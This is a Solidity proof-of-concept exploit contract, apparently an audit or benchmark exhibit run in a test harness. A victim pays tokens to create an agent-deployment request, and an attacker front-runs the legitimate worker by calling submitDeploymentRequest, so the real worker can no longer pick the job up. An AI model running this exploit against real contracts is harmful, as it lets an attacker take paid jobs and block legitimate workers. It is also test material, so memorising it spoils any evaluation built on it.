// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L01_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xA11CE2);

    function _setupToken() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid) private returns (bytes32 rid) {
        vm.prank(VICTIM);
        rid = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupToken();

        bytes4 sel = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

        // Baseline: a legitimate worker can pick up a fresh request.
        bytes32 pidA = keccak256("project-A");
        bytes32 ridA = _createRequest(pidA);
        bytes memory dataA = abi.encodeWithSelector(sel, pidA, ridA);

        vm.prank(WORKER);
        bool okBefore = _probe("workerPickup", address(blueprint), dataA);
        assertTrue(okBefore, "baseline worker pickup failed");

        // Victim creates a second paid request; attacker claims worker role first.
        bytes32 pidB = keccak256("project-B");
        bytes32 ridB = _createRequest(pidB);
        bytes memory attackData = abi.encodeWithSelector(sel, pidB, ridB);

        vm.prank(ATTACKER);
        (bool attackOk,) = address(blueprint).call(attackData);
        assertTrue(attackOk, "attacker could not claim worker role");

        // Legitimate worker can no longer pick up the fresh request.
        bytes memory dataB = abi.encodeWithSelector(sel, pidB, ridB);
        vm.prank(WORKER);
        bool okAfter = _probe("workerPickup", address(blueprint), dataB);
        assertFalse(okAfter, "worker pickup was not blocked");
    }
}
